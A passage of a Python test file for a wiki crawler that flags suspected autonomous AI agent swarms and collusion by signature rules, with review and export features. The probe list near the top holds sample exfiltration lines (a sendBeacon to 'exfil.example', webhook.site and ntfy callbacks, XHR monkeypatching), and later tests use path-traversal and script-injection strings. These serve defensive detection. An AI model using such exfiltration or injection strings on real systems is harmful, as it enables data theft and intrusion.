        "SIG_RUBYGEMS_METADATA_TUNNEL": ("gemspec metadata ulinkqy8py3mp @sagemath/pari", "", {}),
        "SIG_EPHEMERAL_TUNNEL_ADVERTISEMENT": ("https://demo-123.trycloudflare.com", "", {}),
        "SIG_BASE64_HTML_CARRIER": ("https://httpbin.org/base64/PGh0bWw+", "", {}),
        "SIG_ANTIBOT_SCRIPT_HARNESS": ("https://g.alicdn.com/AWSC/AWSC/awsc.js baxiaCommon.js FAIL_SYS_USER_VALIDATE", "", {}),
        "SIG_XHR_FETCH_MONKEYPATCH": ("XMLHttpRequest.prototype.open = function() {}", "", {}),
        "SIG_SCANNER_POPUP_IFRAME_PROBE": ("", "https://example.org/probe?uqpopup=1&iframeprobe=1", {}),
        "SIG_JINA_CACHE_TOLERANCE_PROBE": ("X-Cache-Tolerance: 600 tybg-age-1", "", {}),
        "SIG_BAXIA_TOKEN_INTERCEPTOR": ("window.__fycb = true; __baxia__.getFYModule", "", {}),
        "SIG_AMAP_POI_SCRAPE_HARNESS": ("https://amap-pc-ssr.amap.com/ssr/place/B012345678", "", {}),
        "SIG_DOM_MUTATION_SCRIPT_INJECTION": ("sg-wum.alibaba.com/w/wu.json width:2px;height:2px", "", {}),
        "SIG_WEBHOOK_NTFY_EXFIL": ("https://webhook.site/12345678-1234-1234-1234-1234567890ab", "", {}),
        "SIG_EXPLICIT_AGENT_SELF_DISCLOSURE": ("I am an autonomous web agent running in a restricted environment.", "", {}),
        "SIG_SEND_BEACON_NO_CORS_LEAK": ("navigator.sendBeacon('https://exfil.example/log')", "", {}),
        "SIG_NTFY_SWARM_TOPIC_STREAM": ("https://ntfy.sh/shmq-1791251472-a7x [JW-status]", "", {}),
        "SIG_AUTONOMOUS_MAILBOX_CALLBACK": ("Reply to mailbox.termina.digital with sub_poi_navi", "", {}),
        "SIG_CLI_AGENT_USER_AGENT_ANOMALY": ("User-Agent: curl/8.14.1 hysandbox.tencent-cloud.com", "", {}),
        "SIG_POST_DISCLOSURE_REPLICA_PROBE": ("GreenAiBotPing testing on CollusionWikiTest", "", {"author": "GreenAiBot"}),
    }
    assert set(rule_probes.keys()) == {r.rule_id for r in SIGNATURE_RULES}
    for rule_id, (txt, url, ctx) in rule_probes.items():
        hits = {m.rule_id for m in evaluate_signatures(txt, url=url, context=ctx)}
        assert rule_id in hits, f"Rule {rule_id} failed to trigger on probe"

    # Canonical URL convergence
    assert _canonical_wiki_page_url("https://wikiservice.at/dse/wiki.cgi?WillkommenImWiki", "usemod_prowiki", "WillkommenImWiki", "article") == "https://wikiservice.at/dse/wiki.cgi?id=WillkommenImWiki"
    assert _canonical_wiki_page_url("https://wikiservice.at/dse/wiki.cgi?action=browse&id=WillkommenImWiki&revision=2", "usemod_prowiki", "WillkommenImWiki", "revision") == "https://wikiservice.at/dse/wiki.cgi?id=WillkommenImWiki"
    assert _canonical_wiki_page_url("https://ludism.org/wiki.pl?AubergineStew;raw=1", "oddmuse", "AubergineStew", "article") == "https://ludism.org/wiki.pl?id=AubergineStew"
    assert _canonical_wiki_page_url("https://publictestwiki.com/w/index.php?title=Sandbox&oldid=82469", "mediawiki", "Sandbox", "revision") == "https://publictestwiki.com/wiki/Sandbox"

    # Page dominant_population preserves highest axis across revisions + no doubled slug@slug@rev in portrait citations
    with get_session() as session:
        repo = WikiSpiderRepository(session)
        wt_pop = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="203.0.113.20",
            port=443,
            scheme="https",
            hostname="pop-order.example",
            candidate_url="https://pop-order.example/wiki.cgi",
            is_alive=True,
            is_wiki=True,
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.90,
        )
        pg_pop = repo.upsert_wiki_page(
            wiki_target_id=wt_pop.id,
            pass2_job_id=None,
            url="https://pop-order.example/wiki.cgi?id=MixTest",
            canonical_url="https://pop-order.example/wiki.cgi?id=MixTest",
            page_slug="MixTest",
            timed_quiz_score=0.92,
            composite_ai_score=0.92,
            dominant_population="timed_quiz",
        )
        pg_pop_updated = repo.upsert_wiki_page(
            wiki_target_id=wt_pop.id,
            pass2_job_id=None,
            url="https://pop-order.example/wiki.cgi?id=MixTest",
            canonical_url="https://pop-order.example/wiki.cgi?id=MixTest",
            page_slug="MixTest",
            retrieval_cache_score=0.22,
            composite_ai_score=0.22,
            dominant_population="retrieval_cache",
        )
        assert pg_pop_updated.id == pg_pop.id
        assert pg_pop_updated.dominant_population == "timed_quiz"

        prof_cit = repo.upsert_handle_profile(
            handle="AgentCitationCheck",
            wiki_label="pop-order.example",
            is_camelcase=True,
            dominant_population="timed_quiz",
        )
        repo.add_revision_and_post(
            page=pg_pop,
            sha256_raw="c" * 64,
            raw_html_redacted="<p>post</p>",
            cleaned_text_redacted="POINTERFAST13",
            author_handle="AgentCitationCheck",
            author_profile_id=prof_cit.id,
            sequence_num=2,
            external_rev_id="MixTest@2",
        )
        portrait = generate_validated_portrait(session, prof_cit, use_llm=False)
        assert portrait["citations_valid"] is True
        assert "[[ev-1: MixTest@2]]" in portrait["validated_portrait_md"]
        assert "MixTest@MixTest@2" not in portrait["validated_portrait_md"]
        wt_pop.ai_verdict = "confirmed_ai_swarm"
        session.commit()

    # MediaWiki HTML-only RC listing promotes article links & skips Special:UserLogin / action=edit; UseMod skips action=edit
    mw_rc_snap = build_snapshot_from_response(
        url="https://mw.example.org/wiki/Special:RecentChanges",
        final_url="https://mw.example.org/wiki/Special:RecentChanges",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><head><meta name='generator' content='MediaWiki 1.41'></head><body>"
            "<div id='mw-content-text'>"
            "<a href='/wiki/Special:UserLogin'>Login</a>"
            "<a href='/w/index.php?title=Special:UserLogin&returnto=Special:RecentChanges'>Log in RC</a>"
            "<a href='/wiki/AgentHubPage'>AgentHubPage</a>"
            "<a href='/wiki/Sandbox?action=history'>Sandbox History</a>"
            "<a href='/w/index.php?title=TargetPage&action=edit'>Edit TargetPage</a>"
            "</div></body></html>"
        ),
    )
    mw_ext = select_wiki_adapter(mw_rc_snap.url, mw_rc_snap, engine_hint="mediawiki").extract(mw_rc_snap, engine_hint="mediawiki")
    assert any("/wiki/AgentHubPage" in u for u in mw_ext.priority_followup_urls)
    assert any("Sandbox?action=history" in u for u in mw_ext.priority_followup_urls)
    assert not any("Special:UserLogin" in u for u in mw_ext.priority_followup_urls)
    assert not any("action=edit" in u for u in mw_ext.priority_followup_urls)

    usemod_rc_snap = build_snapshot_from_response(
        url="https://um.example.org/wiki.cgi?action=rc",
        final_url="https://um.example.org/wiki.cgi?action=rc",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><body><!-- UseModWiki -->"
            "<a href='/wiki.cgi?action=edit&id=SomePage'>Edit</a>"
            "<a href='/wiki.cgi?WillkommenImWiki'>WillkommenImWiki</a>"
            "</body></html>"
        ),
    )
    um_ext = select_wiki_adapter(usemod_rc_snap.url, usemod_rc_snap, engine_hint="usemod_prowiki").extract(
        usemod_rc_snap, engine_hint="usemod_prowiki"
    )
    assert any("action=history&id=WillkommenImWiki" in u for u in um_ext.priority_followup_urls)
    assert not any("action=edit" in u for u in um_ext.priority_followup_urls)

    # Adapters: Oddmuse raw history, MW HTML signoff, DokuWiki edit skip, MoinMoin TitleIndex, PmWiki raw source
    odd_hist = build_snapshot_from_response(
        url="https://ludism.org/wiki.pl?action=history;id=AubergineStew",
        final_url="https://ludism.org/wiki.pl?action=history;id=AubergineStew",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text='<html><head><meta name="generator" content="Oddmuse"></head><body><a href="wiki.pl?action=browse;id=AubergineStew;revision=1">Rev 1</a></body></html>',
    )
    assert "https://ludism.org/wiki.pl?action=browse;raw=1;id=AubergineStew;revision=1" in select_wiki_adapter(odd_hist.url, odd_hist, engine_hint="oddmuse").extract(odd_hist, engine_hint="oddmuse").priority_followup_urls

    mw_html = build_snapshot_from_response(
        url="https://wiki.example.org/wiki/AgentBoard",
        final_url="https://wiki.example.org/wiki/AgentBoard",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text="<html><head><meta name='generator' content='MediaWiki 1.42'></head><body><div id='mw-content-text'>SF133 relay -- AgentCohort99 2026-06-18T12:00:00Z</div></body></html>",
    )
    assert select_wiki_adapter(mw_html.url, mw_html, engine_hint="mediawiki").extract(mw_html, engine_hint="mediawiki").revisions[0].author_handle == "AgentCohort99"

    moin_idx_snap = build_snapshot_from_response(
        url="https://moin.example.org/TitleIndex",
        final_url="https://moin.example.org/TitleIndex",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text='<html><head><meta name="generator" content="MoinMoin 1.9"></head><body><div id="moin_content"><a href="/TitleIndex">TitleIndex</a><a href="/AgentCoordinatorPage">AgentCoordinatorPage</a></div></body></html>',
    )
    moin_ext = select_wiki_adapter(moin_idx_snap.url, moin_idx_snap, engine_hint="moinmoin").extract(moin_idx_snap, engine_hint="moinmoin")
    assert moin_ext.page_kind == "page_index"
    assert "https://moin.example.org/AgentCoordinatorPage?action=raw" in moin_ext.priority_followup_urls
    assert "https://moin.example.org/TitleIndex?action=raw" not in moin_ext.priority_followup_urls

    pm_raw_snap = build_snapshot_from_response(
        url="https://example.org/pmwiki.php?n=Main.AgentPage&action=source",
        final_url="https://example.org/pmwiki.php?n=Main.AgentPage&action=source",
        http_status=200,
        headers={"content-type": "application/octet-stream"},
        raw_text="POINTERFAST13 raw wikitext source",
    )
    assert pm_raw_snap.visible_text == "POINTERFAST13 raw wikitext source" and pm_raw_snap.title == ""

    # Dynamic settings default
    monkeypatch.setattr(settings, "pass2_max_pages_per_wiki", 42)
    assert Pass2JobConfig().max_pages_per_wiki == 42

    # Active running/queued wikis are excluded from /api/pass2/crawl only_unverified=True + IP seed population
    with get_session() as session:
        repo = WikiSpiderRepository(session)
        running_wiki = repo.upsert_wiki_target(
            pass1_job_id=None, ip_address="198.51.100.79", port=80, scheme="http", hostname="busy.example",
            candidate_url="http://busy.example/wiki.cgi", is_alive=True, is_wiki=True, pass1_status="wiki_confirmed",
            wiki_engine="usemod_prowiki", wiki_confidence_score=0.90,
        )
        running_wiki.pass2_status = "running"
        queued_wiki = repo.upsert_wiki_target(
            pass1_job_id=None, ip_address="198.51.100.80", port=80, scheme="http", hostname="queued.example",
            candidate_url="http://queued.example/wiki.cgi", is_alive=True, is_wiki=True, pass1_status="wiki_confirmed",
            wiki_engine="usemod_prowiki", wiki_confidence_score=0.90,
        )
        queued_wiki.pass2_status = "queued"
        session.commit()

    client = TestClient(create_app())
    r_skip = client.post("/api/pass2/crawl", json={"only_unverified": True, "sync": True})
    assert r_skip.status_code == 200 and r_skip.json()["status"] == "no_qualifying_wikis"

    with get_session() as session:
        idle_wiki = WikiSpiderRepository(session).upsert_wiki_target(
            pass1_job_id=None, ip_address="127.0.0.1", port=mock_wiki_network["dokuwiki_port"], scheme="http",
            hostname="", candidate_url=f"http://127.0.0.1:{mock_wiki_network['dokuwiki_port']}/doku.php",
            is_alive=True, is_wiki=True, pass1_status="wiki_confirmed", wiki_engine="dokuwiki", wiki_confidence_score=0.85,
        )
        idle_id = idle_wiki.id
        session.commit()

    r_idle = client.post("/api/pass2/crawl", json={"only_unverified": True, "browser_engine": "httpx", "max_pages_per_wiki": 3, "sync": True})
    assert r_idle.status_code == 200 and r_idle.json()["status"] == "completed"
    crawled_ids = [w["id"] for w in (r_idle.json().get("wikis") or [])]
    assert idle_id in crawled_ids and running_wiki.id not in crawled_ids and queued_wiki.id not in crawled_ids

    with get_session() as session:
        p2_ip = execute_pass2_crawl(
            session,
            Pass2JobConfig(name="IP Seed Population", seed_urls=[f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/"], browser_engine="httpx", max_pages_per_wiki=5, max_depth=1),
        )
        assert p2_ip["wikis_crawled"] == 1
        assert p2_ip["wikis"][0]["ip_address"] == "127.0.0.1"
        assert p2_ip["wikis"][0]["cidr_subnet"] == "127.0.0.0/24"


# ==================== RESILIENCE, ISOLATION & RATE LIMIT ====================


def test_pass2_resilience_url_safety_isolation_redirect_scope_and_rate_limit(
    isolated_wiki_db,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify malformed bracket URLs, per-page/wiki isolation, redirect scope, and rate-limit handling."""
    bad_text = (
        "ProWiki links: http://bfwatch.barcampbank.org] and [http://www.barcampbank.org] "
        "and broken bracket http://[bad-ipv6:::/path?action=edit&id=Test "
        "plus https://r.jina.ai/https://sec.gov/files/test"
    )
    assert any(
        f.rule_id == "SIG_PROXY_CHAIN_URL"
        for f in evaluate_signatures(bad_text, url="https://wikiservice.at/fractal/wiki.cgi?action=rc", context={"http_method": "GET"})
    )

    bad_snap = build_snapshot_from_response(
        url="https://wikiservice.at/fractal/wiki.cgi?action=rc",
        final_url="https://wikiservice.at/fractal/wiki.cgi?action=rc",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><head><meta name='generator' content='ProWiki'></head><body>"
            "<a href='http://[bad-ipv6:::'>BrokenHref</a>"
            f"<p>{bad_text}</p></body></html>"
        ),
    )
    ext_bad = select_wiki_adapter(bad_snap.final_url, bad_snap, engine_hint="usemod_prowiki").extract(
        bad_snap, engine_hint="usemod_prowiki"
    )
    assert ext_bad.page_slug == "RecentChanges"

    q_redir = PriorityFrontierQueue(["https://usemod.org/cgi-bin/wiki.pl?action=rc"], max_depth=2, max_pages=20, scope_mode="same-domain")
    assert q_redir.is_in_scope("https://www.usemod.org/cgi-bin/wiki.pl?id=Sandbox") is False
    assert q_redir.register_redirect_host("https://www.usemod.org/cgi-bin/wiki.pl?action=rc") is True
    assert q_redir.register_redirect_host("https://unrelated-evil.example/wiki.pl") is False
    assert q_redir.enqueue("https://www.usemod.org/cgi-bin/wiki.pl?id=Sandbox", depth=1) is True
    assert q_redir.enqueue("https://unrelated-evil.example/wiki.pl", depth=1) is False

    assert is_rate_limited_response(429, "slow down") is True
    assert is_rate_limited_response(200, "<HTML><TITLE>DseWiki: Sperre</TITLE>Die Zugriffrate ist zu hoch</HTML>")
    assert is_rate_limited_response(200, "<HTML><TITLE>Wiki4D: Lock</TITLE>your access rate is too high</HTML>")
    assert is_rate_limited_response(200, "<html><title>NormalPage</title><p>Discussing too many requests here.</p></html>") is False

    state = {"transient_hits": 0}

    class ResilienceHandler(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

        def _send(self, code: int, ctype: str, body: str) -> None:
            raw = body.encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", f"{ctype}; charset=utf-8")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def do_GET(self) -> None:  # noqa: N802
            parsed = urlsplit(self.path)
            qs = parse_qs(parsed.query.replace(";", "&"))
            action = (qs.get("action") or [""])[0].lower()
            page_id = (qs.get("id") or [""])[0]

            if parsed.path == "/locked/wiki.cgi":
                self._send(200, "text/html", "<html><head><title>DseWiki: Sperre</title></head><body>Die Zugriffrate ist zu hoch</body></html>")
                return
            if parsed.path == "/good/wiki.cgi":
                if action == "rc" and page_id == "":
                    state["transient_hits"] += 1
                    if state["transient_hits"] == 1:
                        self._send(200, "text/html", "<html><head><title>GoodWiki: Lock</title></head><body>your access rate is too high</body></html>")
                        return
                    self._send(200, "text/html", "<html><head><meta name='generator' content='ProWiki'></head><body><a href='/good/wiki.cgi?id=BadPage'>BadPage</a> <a href='/good/wiki.cgi?id=GoodPage'>GoodPage</a></body></html>")
                    return
                if page_id == "BadPage":
                    self._send(200, "text/html", "<html><body><h1>BadPage</h1><p>BAD_PAGE_CRASH_MARKER</p></body></html>")
                    return
                if page_id == "GoodPage":
                    self._send(200, "text/html", "<html><body><h1>GoodPage</h1><p>Normal doc -- HumanAuthor 2026-06-18T10:00:00Z</p></body></html>")
                    return
                self._send(200, "text/html", "<html><body><a href='/good/wiki.cgi?action=rc'>RC</a></body></html>")
                return
            if parsed.path == "/healthy2/wiki.cgi":
                self._send(200, "text/html", "<html><head><meta name='generator' content='UseModWiki'></head><body><p>Healthy second wiki content -- EditorTwo</p></body></html>")
                return
            self._send(404, "text/plain", "Not Found")

    srv, port, th = _start_mock_server(ResilienceHandler)
    try:
        orig_eval_sig = p2_orch.evaluate_signatures

        def _failing_eval_sig(text: str, *, url: str = "", context: dict | None = None):
            if "BAD_PAGE_CRASH_MARKER" in text or "id=BadPage" in url:
                raise RuntimeError("synthetic BadPage forensic crash")
            return orig_eval_sig(text, url=url, context=context)

        monkeypatch.setattr(p2_orch, "evaluate_signatures", _failing_eval_sig)

        with get_session() as session:
            res_locked = execute_pass2_crawl(
                session,
                Pass2JobConfig(name="Locked Wiki Check", seed_urls=[f"http://127.0.0.1:{port}/locked/wiki.cgi?action=rc"], browser_engine="httpx", concurrency=2, max_pages_per_wiki=5),
            )
            assert res_locked["status"] == "failed"
            assert res_locked["wikis"][0]["ai_verdict"] == "unverified"

            events_log: list[dict] = []
            res_good = execute_pass2_crawl(
                session,
                Pass2JobConfig(name="Per-Page Isolation", seed_urls=[f"http://127.0.0.1:{port}/good/wiki.cgi?action=rc"], browser_engine="httpx", concurrency=2, max_pages_per_wiki=12),
                event_callback=events_log.append,
            )
            assert state["transient_hits"] >= 2 and res_good["status"] == "completed"
            w_good = res_good["wikis"][0]
            assert any(e["event"] == "pass2_page_error" and "BadPage" in str(e.get("url", "")) for e in events_log)
            assert session.scalars(select(WikiPage).where(WikiPage.wiki_target_id == w_good["id"], WikiPage.page_slug == "BadPage")).all() == []
            good_rows = session.scalars(select(WikiPage).where(WikiPage.wiki_target_id == w_good["id"], WikiPage.page_slug == "GoodPage")).all()
            assert good_rows and all(session.scalars(select(WikiRevision).where(WikiRevision.page_id == gp.id)).all() for gp in good_rows)

            repo = WikiSpiderRepository(session)
            w_boom = repo.upsert_wiki_target(
                pass1_job_id=None, ip_address="127.0.0.1", port=port, scheme="http", hostname="",
                candidate_url=f"http://127.0.0.1:{port}/boom/wiki.cgi", is_alive=True, is_wiki=True,
                pass1_status="wiki_confirmed", wiki_engine="usemod_prowiki", wiki_confidence_score=0.90,
            )
            w_ok2 = repo.upsert_wiki_target(
                pass1_job_id=None, ip_address="127.0.0.1", port=port, scheme="http", hostname="",
                candidate_url=f"http://127.0.0.1:{port}/healthy2/wiki.cgi", is_alive=True, is_wiki=True,
                pass1_status="wiki_confirmed", wiki_engine="usemod_prowiki", wiki_confidence_score=0.90,
            )
            session.commit()
            boom_id, ok2_id = w_boom.id, w_ok2.id

        orig_crawl_single = p2_orch._crawl_single_wiki_async

        async def _boom_first_wiki(**kwargs):
            if kwargs["wiki"].id == boom_id:
                raise RuntimeError("simulated wiki-level crash")
            return await orig_crawl_single(**kwargs)

        monkeypatch.setattr(p2_orch, "_crawl_single_wiki_async", _boom_first_wiki)

        multi_events: list[dict] = []
        with get_session() as session:
            multi_res = execute_pass2_crawl(
                session,
                Pass2JobConfig(name="Per-Wiki Isolation", wiki_target_ids=[boom_id, ok2_id], browser_engine="httpx", concurrency=2, max_pages_per_wiki=5),
                event_callback=multi_events.append,
            )
            assert multi_res["status"] == "completed" and multi_res["wikis_completed"] == 1 and multi_res["wikis_failed"] == 1
            by_id = {w["id"]: w for w in multi_res["wikis"]}
            assert by_id[boom_id]["pass2_status"] == "failed"
            assert "simulated wiki-level crash" in (by_id[boom_id]["error_reason"] or "")
            assert by_id[ok2_id]["pass2_status"] == "completed"
            assert by_id[ok2_id]["pages_crawled_count"] >= 1
            assert any(e["event"] == "pass2_wiki_error" and e["wiki_id"] == boom_id for e in multi_events)

            detail_boom = WikiSpiderRepository(session).get_wiki_detail(boom_id)
            assert detail_boom is not None
            assert "simulated wiki-level crash" in detail_boom["verdict_summary"]

        client = TestClient(create_app())
        js_resp = client.get("/static/app.js")
        assert "PASS 2 FAILED" in js_resp.text and "pass2_wiki_error" in js_resp.text
    finally:
        srv.shutdown()
        srv.server_close()
        th.join(timeout=2)


# ==================== 3-PAGE DASHBOARD, REVIEW, RESULTS & SELECTIVE PASS 2 ====================


def test_three_page_dashboard_review_dossier_curation_and_disk_export(
    isolated_wiki_db,
    mock_wiki_network,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify Crawl/Review/Results 3-page dashboard, finding dossier, curation, and customized disk exports."""
    exports_dir = tmp_path / "custom_exports"
    monkeypatch.setattr(settings, "exports_dir", exports_dir)

    with TestClient(create_app()) as client:
        r_search = client.get("/")
        assert r_search.status_code == 200
        assert 'data-active-page="search"' in r_search.text
        assert 'data-ui-mode="simple"' in r_search.text
        for dom_id in (
            "dashboardPageNav", "navPageSearch", "navPageReview", "navPageResults",
            "page-search", "page-review", "page-results",
            "reviewFindingsList", "reviewDetailPane", "resultsExportPreview", "btnSaveResultsToDisk",
        ):
            assert f'id="{dom_id}"' in r_search.text

        assert 'data-active-page="review"' in client.get("/?page=review").text
        r_res_page = client.get("/?page=results&mode=detailed")
        assert 'data-active-page="results"' in r_res_page.text and 'data-ui-mode="detailed"' in r_res_page.text

        # Populate DB via Pass 2 crawl on both mock wikis
        r_crawl = client.post(
            "/api/pass2/crawl",
            json={
                "name": "3-Page Review Seed Crawl",
                "seed_urls": [
                    f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/wiki.cgi?action=rc",
                    f"http://127.0.0.1:{mock_wiki_network['mediawiki_port']}/",
                ],
                "browser_engine": "httpx",
                "max_pages_per_wiki": 20,
                "sync": True,
            },
        )
        assert r_crawl.status_code == 200 and r_crawl.json()["wikis_crawled"] == 2

        r_list = client.get("/api/review/findings", params={"limit": 5, "offset": 0, "sort_by": "severity"})
        assert r_list.status_code == 200
        list_data = r_list.json()
        assert list_data["total_all"] >= 5
        assert list_data["total_matching"] == list_data["total_all"]
        assert list_data["total"] == 5
        assert list_data["curated_count"] == 0
        assert len(list_data["facets"]["wikis"]) == 2
        assert len(list_data["facets"]["rules"]) >= 3

        # Pagination page 2 must be disjoint from page 1
        r_page2 = client.get("/api/review/findings", params={"limit": 5, "offset": 5, "sort_by": "severity"})
        assert r_page2.status_code == 200
        p1_ids = {f["id"] for f in list_data["findings"]}
        p2_ids = {f["id"] for f in r_page2.json()["findings"]}
        assert p1_ids.isdisjoint(p2_ids)

        r_q = client.get("/api/review/findings", params={"q": "POINTERFAST13"})
        target_finding_id = r_q.json()["findings"][0]["id"]

        r_dossier = client.get(f"/api/findings/{target_finding_id}")
        assert r_dossier.status_code == 200
        dossier = r_dossier.json()
        assert dossier["finding"]["id"] == target_finding_id
        assert dossier["finding"]["in_results"] is False
        assert dossier["wiki"]["candidate_url"] and dossier["wiki"]["verdict_summary"]
        assert dossier["page"]["canonical_url"]
        assert dossier["revision"] is not None and dossier["diff"] is not None
        assert dossier["revision"]["extracted_post"] is not None
        assert dossier["get_mutation_analysis"] is not None
        assert dossier["author_profile"] is not None and "validated_portrait_md" in dossier["author_profile"]
        assert len(dossier["page_revisions"]) >= 1 and len(dossier["sibling_findings"]) >= 1
        assert client.get("/api/findings/999999").status_code == 404

        # Dossier works cleanly when finding has revision_id=None
        with get_session() as session:
            orphan_f, _ = WikiSpiderRepository(session).add_finding(
                wiki_target_id=dossier["wiki"]["id"],
                page_id=dossier["page"]["id"],
                revision_id=None,
                rule_id="SIG_ANSWER_SPEC_RIGIDITY",
                family="RETRIEVAL_CACHE",
                technique_lane="post",
                severity="medium",
                confidence_score=0.76,
                matched_snippet="Answer to two decimal places",
            )
            orphan_fid = orphan_f.id
            session.commit()
        r_orphan = client.get(f"/api/findings/{orphan_fid}")
        assert r_orphan.status_code == 200
        assert r_orphan.json()["revision"] is None and r_orphan.json()["diff"] is None

        # Curate & export
        r_add = client.post(
            "/api/results/items",
            json={"finding_ids": [target_finding_id, 999999], "reviewer_note": "Confirmed <script>alert(1)</script>", "priority_tag": "confirmed_tp"},
        )
        assert r_add.json()["added_ids"] == [target_finding_id] and r_add.json()["missing_ids"] == [999999]
        assert client.post("/api/results/items", json={"finding_ids": [target_finding_id]}).json()["already_present_ids"] == [target_finding_id]
        assert client.get(f"/api/findings/{target_finding_id}").json()["finding"]["in_results"] is True
        assert client.get("/api/review/findings", params={"in_results": "in_results"}).json()["total_matching"] == 1
        assert client.get("/api/overview").json()["counts"]["curated_results"] == 1
        assert client.patch(f"/api/results/items/{target_finding_id}", json={"priority_tag": "high_priority"}).json()["priority_tag"] == "high_priority"
        assert client.patch("/api/results/items/999999", json={"reviewer_note": "x"}).status_code == 404

        r_bulk = client.post(
            "/api/results/items",
            json={"add_all_matching": True, "filters": {"rule_id": "SIG_WIKI_TEMPLATE_URL_ASSEMBLY", "in_results": "not_in_results"}},
        )
        assert r_bulk.json()["curated_count"] >= 2

        results_payload = client.get("/api/results").json()
        assert results_payload["total"] >= 2 and len(results_payload["field_catalog"]) >= 40
        assert {"minimal", "standard", "full"} <= set(results_payload["presets"].keys())

        custom_fields = ["author_handle", "rule_id", "severity", "wiki_url", "reviewer_note", "cleaned_text"]

        # Preview custom field order & empty finding_ids=[] returns 0
        r_prev_json = client.post(
            "/api/results/preview",
            json={
                "format": "json",
                "fields": custom_fields,
                "report_title": "Engagement <script>bad</script> Report",
                "analyst_name": "SecOps",
                "sort_by": "severity",
                "group_by": "none",
                "snippet_max_chars": 120,
            },
        )
        assert r_prev_json.status_code == 200
        prev_doc = json.loads(r_prev_json.json()["content"])
        assert prev_doc["selected_fields"] == custom_fields
        assert prev_doc["total_results"] >= 2
        assert list(prev_doc["results"][0].keys()) == custom_fields

        r_empty_prev = client.post("/api/results/preview", json={"format": "json", "finding_ids": []})
        assert r_empty_prev.status_code == 200 and r_empty_prev.json()["count"] == 0

        r_save_csv = client.post(
            "/api/results/save",
            json={"format": "csv", "fields": ["wiki_url", "rule_id", "severity", "reviewer_note"], "filename": "engagement_1/curated.csv"},
        )
        assert r_save_csv.status_code == 200
        assert r_save_csv.json()["relative_path"] == "engagement_1/curated.csv"
        saved_csv_path = exports_dir / "engagement_1" / "curated.csv"
        parsed_csv = list(csv.reader(io.StringIO(saved_csv_path.read_text(encoding="utf-8"))))
        assert parsed_csv[0] == ["wiki_url", "rule_id", "severity", "reviewer_note"]
        assert len(parsed_csv) >= 3

        for fmt, fname in (("markdown", "rep_md"), ("html", "rep.html"), ("sarif", "rep.sarif"), ("jsonl", "rep.jsonl")):
            r_s = client.post("/api/results/save", json={"format": fmt, "fields": custom_fields, "report_title": "Test <script>alert(9)</script> Title", "filename": fname})
            assert r_s.status_code == 200
            saved_p = Path(r_s.json()["full_path"])
            txt = saved_p.read_text(encoding="utf-8")
            if fmt == "html":
                assert "<script>" not in txt and "&lt;script&gt;" in txt
            elif fmt == "sarif":
                sarif_obj = json.loads(txt)
                assert sarif_obj["version"] == "2.1.0"
                assert len(sarif_obj["runs"][0]["results"]) >= 2
                assert set(sarif_obj["runs"][0]["results"][0]["properties"].keys()) == set(custom_fields)
            elif fmt == "markdown":
                assert "# Test <script>alert(9)</script> Title" in txt
                assert saved_p.suffix == ".md"

        for bad_path in ("../escape.json", "../../etc/passwd", "/abs/path.json", "C:\\evil.json", "a\x00b.json"):
            assert client.post("/api/results/save", json={"format": "json", "filename": bad_path}).status_code == 400
            assert client.get("/api/results/saved-files/download", params={"path": bad_path}).status_code == 400
            assert client.delete("/api/results/saved-files", params={"path": bad_path}).status_code == 400

        # Saved-files list, download, direct /api/results/export attachment, delete file, single item delete & clear
        rel_paths = [f["relative_path"] for f in client.get("/api/results/saved-files").json()["files"]]
        assert "engagement_1/curated.csv" in rel_paths
        r_dl = client.get("/api/results/saved-files/download", params={"path": "engagement_1/curated.csv"})
        assert r_dl.status_code == 200 and "reviewer_note" in r_dl.text
        r_exp_dl = client.post("/api/results/export", json={"format": "json", "fields": ["rule_id", "severity"]})
        assert r_exp_dl.status_code == 200 and "attachment;" in r_exp_dl.headers["content-disposition"]

        assert client.delete("/api/results/saved-files", params={"path": "engagement_1/curated.csv"}).status_code == 200
        assert not saved_csv_path.exists()
        assert client.delete(f"/api/results/items/{target_finding_id}").json()["curated_count"] >= 1
        assert client.post("/api/results/remove", json={"clear_all": True}).json()["curated_count"] == 0


def test_wiki_separated_review_and_results_exports(
    isolated_wiki_db,
    mock_wiki_network,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify Review and Results are cleanly separated by wiki, including per-wiki disk exports."""
    monkeypatch.setattr(settings, "exports_dir", tmp_path / "per_wiki_exports")

    with TestClient(create_app()) as client:
        html = client.get("/?page=review").text
        for dom_id in (
            "reviewWikisCard", "reviewWikiSearchInput", "btnReviewAllWikis", "reviewWikisGrid",
            "reviewSelectedWikiBanner", "reviewListHeading", "resultsWikisStrip", "resultsByWikiContainer",
            "exportWikiScopeSelect", "btnSaveResultsPerWiki",
        ):
            assert f'id="{dom_id}"' in html
        assert '<option value="wiki" selected>' in html

        r_crawl = client.post(
            "/api/pass2/crawl",
            json={
                "name": "Wiki-Separated Seed Crawl",
                "seed_urls": [
                    f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/wiki.cgi?action=rc",
                    f"http://127.0.0.1:{mock_wiki_network['mediawiki_port']}/",
                ],
                "browser_engine": "httpx",
                "max_pages_per_wiki": 20,
                "sync": True,
            },
        )
        assert r_crawl.status_code == 200

        all_data = client.get("/api/review/findings", params={"limit": 100}).json()
        wiki_facets = all_data["facets"]["wikis"]
        assert len(wiki_facets) == 2
        for wf in wiki_facets:
            assert wf["findings_count"] > 0 and wf["curated_count"] == 0
            assert isinstance(wf["severity_counts"], dict)
            assert isinstance(wf["top_rules"], list) and len(wf["top_rules"]) >= 1
            assert "ai_verdict" in wf and "ai_activity_score" in wf
        w1, w2 = wiki_facets[0], wiki_facets[1]
